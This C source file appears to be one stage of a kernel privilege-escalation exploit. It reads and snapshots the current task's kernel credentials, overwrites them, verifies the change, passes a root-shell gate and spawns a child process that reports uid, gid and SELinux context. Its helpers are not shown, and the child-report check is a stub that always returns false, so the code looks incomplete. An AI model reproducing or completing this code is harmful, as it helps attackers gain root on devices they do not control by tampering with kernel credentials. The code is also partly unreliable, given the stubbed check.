#include "payload.h"

#include <string.h>

bool validate_root_child_report(struct payload_ctx *ctx)
{
    (void)ctx;
    return false;
}

void fill_root_child_report(struct payload_ctx *ctx, char *out, size_t cap)
{
    if (!out || cap == 0)
        return;

    snprintf(out, cap,
             "uid=%lu gid=%lu context=%s",
             ctx->self_uid, ctx->self_gid, ctx->selinux_context);
}

enum stage_result run_stage8_root_probe(struct payload_ctx *ctx)
{
    struct cred_snapshot snapshot = {0};
    pid_t child;

    if (!validate_kernel_root_cred(ctx))
        return STAGE_FAIL_CRED;
    if (!validate_init_task_layout(ctx))
        return STAGE_FAIL_CRED;
    if (!find_task_stable(ctx))
        return STAGE_FAIL_CRED;

    if (kernel_read_virtual(ctx, ctx->cred_addr, &snapshot, sizeof(snapshot)) == 0)
        snapshot.captured = true;

    if (write_cred_fields(ctx) != 0) {

        (void)restore_cred_fields(ctx, &snapshot);
        return STAGE_FAIL_CRED;
    }

    if (!verify_cred_fields(ctx)) {
        (void)restore_cred_fields(ctx, &snapshot);
        return STAGE_FAIL_CRED;
    }

    if (!root_shell_security_gate(ctx))
        return STAGE_FAIL_CRED;

    child = exec_child(ctx);
    if (child <= 0) {
        (void)restore_cred_fields(ctx, &snapshot);
        return STAGE_FAIL_CRED;
    }

    if (!validate_root_child_report(ctx))
        return STAGE_FAIL_CRED;

    return STAGE_OK;
}

